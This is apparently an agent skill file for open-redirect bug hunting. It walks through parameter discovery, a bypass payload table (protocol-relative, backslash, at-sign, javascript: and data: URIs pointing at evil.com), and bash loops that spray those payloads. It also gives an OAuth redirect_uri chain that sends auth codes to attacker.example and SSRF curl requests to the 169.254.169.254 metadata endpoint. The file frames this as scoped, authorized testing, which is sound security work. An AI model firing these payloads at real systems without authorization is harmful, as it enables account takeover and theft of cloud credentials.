---
name: hunt-open-redirect
description: >
  Use when testing redirect parameters (?redirect=, ?next=, ?returnTo=, ?url=, ?callback=), client-side DOM navigation sinks (location.href, location.assign, window.open), or redirect-to-OAuth / redirect-to-SSRF chains. Do not use for Host-header-driven redirects (use hunt-host-header) or OAuth redirect_uri parser bugs without a redirect gadget (use hunt-oauth).
---

# Open Redirect Testing

## Objective

Identify and verify server-side and DOM-based open redirects, escalating standalone Low redirects into OAuth token theft, XSS, or SSRF chains.

## When To Use

- Parameters like `?redirect=`, `?next=`, `?url=`, `?returnTo=`, `?continue=`, `?callback=`, `/logout?returnTo=`, `/login?next=`.
- JS assigning `location.search` / `location.hash` into `location.*` or `window.open()`.
- **Do NOT use when** testing Host/X-Forwarded-Host redirects (use `hunt-host-header`) or direct OAuth `redirect_uri` flaws without a redirect gadget (use `hunt-oauth`).

## Workflow Steps

### HUNT-OPEN-REDIRECT — Open Redirect

## Crown Jewel Targets

Open redirect alone is Low. Chained to OAuth = Critical (ATO).

**Highest-value chains:**
- **Open redirect → OAuth auth code theft** — redirect_uri contains open redirect on trusted domain → auth code sent to attacker → ATO
- **Open redirect → phishing** — users trust the URL because it starts with target.com
- **Open redirect → SSRF escalation** — if redirect followed server-side → SSRF
- **Open redirect → session fixation** — force user to login endpoint with pre-set session

---

## Attack Surface Signals

```
?redirect=
?next=
?url=
?return=
?returnTo=
?continue=
?dest=
?destination=
?go=
?forward=
?location=
?target=
?redir=
?redirect_uri=
?callback=
?checkout_url=
?success_url=
?cancel_url=
/logout?returnTo=
/login?next=
/sso?callback=
```

---

## Bypass Table

| Technique | Payload |
|-----------|---------|
| Basic | `https://evil.com` |
| Protocol relative | `//evil.com` |
| Backslash bypass | `/\\evil.com` |
| At-sign confusion | `https://target.com@evil.com` |
| Double slash | `//evil.com/%2F..` |
| URL encoding | `%2Fevil.com` |
| Null byte | `evil.com%00target.com` |
| Whitespace | `evil.com%09` or `%20` |
| JavaScript URI | `javascript:window.location='https://evil.com'` |
| Data URI | `data:text/html,<script>window.location='https://evil.com'</script>` |
| Subdomain | `https://target.com.evil.com` |
| Fragment | `https://evil.com#.target.com` |

---

## Step-by-Step Hunting Methodology

### Phase 1 — Discover Redirect Parameters
```bash
### Extract all redirect candidates from crawl
cat recon/$TARGET/urls.txt | gf redirect > recon/$TARGET/redirect-candidates.txt
wc -l recon/$TARGET/redirect-candidates.txt

### Less common param names
grep -E "(\?|&)(return|next|dest|go|forward|location|to|jump|target|out|link|logout)" \
  recon/$TARGET/urls.txt >> recon/$TARGET/redirect-candidates.txt
```

### Phase 2 — Basic Test
```bash
COLLAB="https://evil.com"
cat recon/$TARGET/redirect-candidates.txt | qsreplace "$COLLAB" | while read url; do
  LOC=$(curl -s -I --max-redirs 0 "$url" | grep -i "^location:")
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" --max-redirs 0 "$url")
  [ -n "$LOC" ] && echo "$STATUS | $LOC | $url"
done
```

### Phase 3 — Bypass Techniques
```bash
BASE_URL="https://$TARGET/redirect?url="
PAYLOADS=(
  "https://evil.com"
  "//evil.com"
  "/\\evil.com"
  "https://$TARGET@evil.com"
  "https://evil.com%23.$TARGET"
  "https://evil.com%09"
)
for P in "${PAYLOADS[@]}"; do
  LOC=$(curl -s -I --max-redirs 0 "${BASE_URL}${P}" | grep -i "^location:")
  echo "$P → $LOC"
done
```

### Phase 3b — DOM-based open redirect (client-side sink)
Server-side `Location:` grepping misses redirects that happen purely in JS. Source (`location.hash`/`location.search`/`document.referrer`) assigned to a navigation sink.
```bash
grep -rEn "location *=|location\.(href|assign|replace)\(|window\.open\(" recon/$TARGET/ --include="*.js" \
  | grep -iE "location\.(hash|search)|URLSearchParams|getParameter|referrer"
### Confirm in a browser (curl can't): open  https://$TARGET/page#https://evil.com  (or ?url=...)
### Common shape:  var u=new URLSearchParams(location.search).get('url'); location=u;
```
(PortSwigger: DOM-based open redirection.)

### Phase 4 — OAuth Chain Test
```bash
### If target has OAuth, check if redirect_uri accepts open redirect
grep -i "oauth\|authorize\|redirect_uri" recon/$TARGET/urls.txt | head -20

### Construct OAuth URL with open redirect as redirect_uri
### Normal: redirect_uri=https://target.com/callback
### Attack: redirect_uri=https://target.com/redirect?url=https://evil.com
OAUTH_URL="https://$TARGET/oauth/authorize"
curl -sv "$OAUTH_URL?response_type=code&client_id=CLIENT_ID&redirect_uri=https://$TARGET/redirect%3Furl%3Dhttps%3A%2F%2Fevil.com" 2>&1 | grep -i "location:"
```

### Phase 5 — Server-Side Redirect (SSRF escalation)
```bash
### If the app fetches the redirect target server-side (302 fetch follow)
curl -s "https://$TARGET/proxy?url=https://evil.com/redirect-to-169.254.169.254/latest/meta-data/"

### Or: if app makes HTTP request to the redirect destination
curl -s "https://$TARGET/fetch?url=http://169.254.169.254/latest/meta-data/" \
  -H "Cookie: $SESSION"
```

---

## Automation
```bash
### openredirex
pip3 install openredirex
openredirex -l recon/$TARGET/redirect-candidates.txt -p evil.com

### nuclei
nuclei -u https://$TARGET -t redirect/ -severity medium,high

### gf + qsreplace
cat recon/$TARGET/urls.txt | gf redirect | qsreplace "https://evil.com" | \
  xargs -I{} curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" --max-redirs 0 {}
```

---

## Chain Table

| Open redirect finding | Chain to | Impact |
|----------------------|----------|--------|
| Any open redirect | OAuth redirect_uri bypass | Auth code theft → ATO |
| Any open redirect | Phishing URL with target domain | Social engineering |
| Server-side redirect | SSRF via followed redirect | Internal service access |
| Logout redirect | Session fixation | Force login with known session |

---

## Validation

✅ Location header in response points to evil.com (your controlled domain)
✅ Browser follows redirect to attacker-controlled page

**Severity:**
- Redirect alone: Low (most engagements)
- Chains to OAuth code theft → ATO: High/Critical
- Chains to phishing with brand name: Low-Medium
- Server-side → SSRF: High

<!-- VULNIX-ADDED: Browser scheme-less https:evil.com normalization & meta-refresh HTML redirect checks -->
### Scheme-Normalization (`https:evil.com`, `///evil.com`) & `<meta>` Refresh Checks
- **`https:evil.com` & `///evil.com`**: Browsers normalize `https:evil.com` (missing `//`) and `///evil.com` in `Location:` headers or `window.location` assignments to `https://evil.com/` while naive URL validators (`startsWith('/')` or `urlparse().netloc == ''`) treat them as relative paths.
- **`<meta http-equiv="refresh">` fallback**: When `302 Location:` is sanitized, inspect the HTML body for reflected `<meta http-equiv="refresh" content="0;url=...">` or JS `setTimeout(() => location = ...)`.

<!-- VULNIX-ADDED: Class-specific System One verification criteria -->
## Verification (System One)

- **Actual Off-Origin Navigation Proof**: Verify in HTTP `Location:` headers or a real browser (for DOM sinks) that navigation actually leaves the origin to `evil.example`.
- **Honest Severity & Chain Proof**: Standalone open redirects are Low under most client severity criteria; prove OAuth code theft, `javascript:` XSS, or server-side SSRF before claiming High/Critical.
- No finding from this skill is reported as confirmed until it also passes the triage-validation 7-Question Gate.

<!-- VULNIX-ADDED: Authorized scope and class-specific safety boundaries -->
## Boundaries

- Follow `scope.md` strictly. Redirect only to an inert canary domain (`evil.example` or your controlled listener); never phish real users.

<!-- VULNIX-ADDED: Worked Vulnix confirmed finding example -->
<!-- VULNIX-ADDED: sub-agent mapping -->
## Sub-Agent Mapping
- **recon-agent:** Collects redirect parameters (`next=`, `url=`, `returnTo=`, `redirect_uri=`) from crawls and `gf redirect`.
- **test-agent:** Tests `//evil`, `/\evil`, `@` authority confusion, CRLF/whitespace bypasses, and chains open redirects into OAuth `redirect_uri` or SSRF.
- **verification-agent:** Runs this skill's `## Verification (System One)` section, then the `triage-validation` 7-Question Gate, before any finding is confirmed.
- **report-agent:** Not applicable — findings flow to `report-writing` (or `redteam-report-template` / `bugcrowd-reporting`) after `verification-agent` confirms them.

## Example Output

- **Type**: Open Redirect Chained to OAuth Authorization Code Theft (CWE-601)
- **Endpoint/Target**: `GET /logout?returnTo=` -> `GET /oauth/authorize`
- **Evidence**: `/logout?returnTo=/\\attacker.example` returns `302 Location: /\\attacker.example`, which Chromium normalizes to `https://attacker.example/`. Passing it as OAuth `redirect_uri` delivered `qa-alice` `code=...` to `attacker.example`.
- **Severity**: High (CVSS 8.1) — OAuth authorization code exfiltration.
- **Reproduction Steps**:
  1. Confirm `curl -sI --max-redirs 0 "https://target.example/logout?returnTo=/\\\\attacker.example"` returns `Location: /\\attacker.example`.
  2. Navigate `/oauth/authorize` with that URL as `redirect_uri` and capture `?code=` on `attacker.example`.

<!-- VULNIX-ADDED: Vulnix sub-agent phase mapping -->
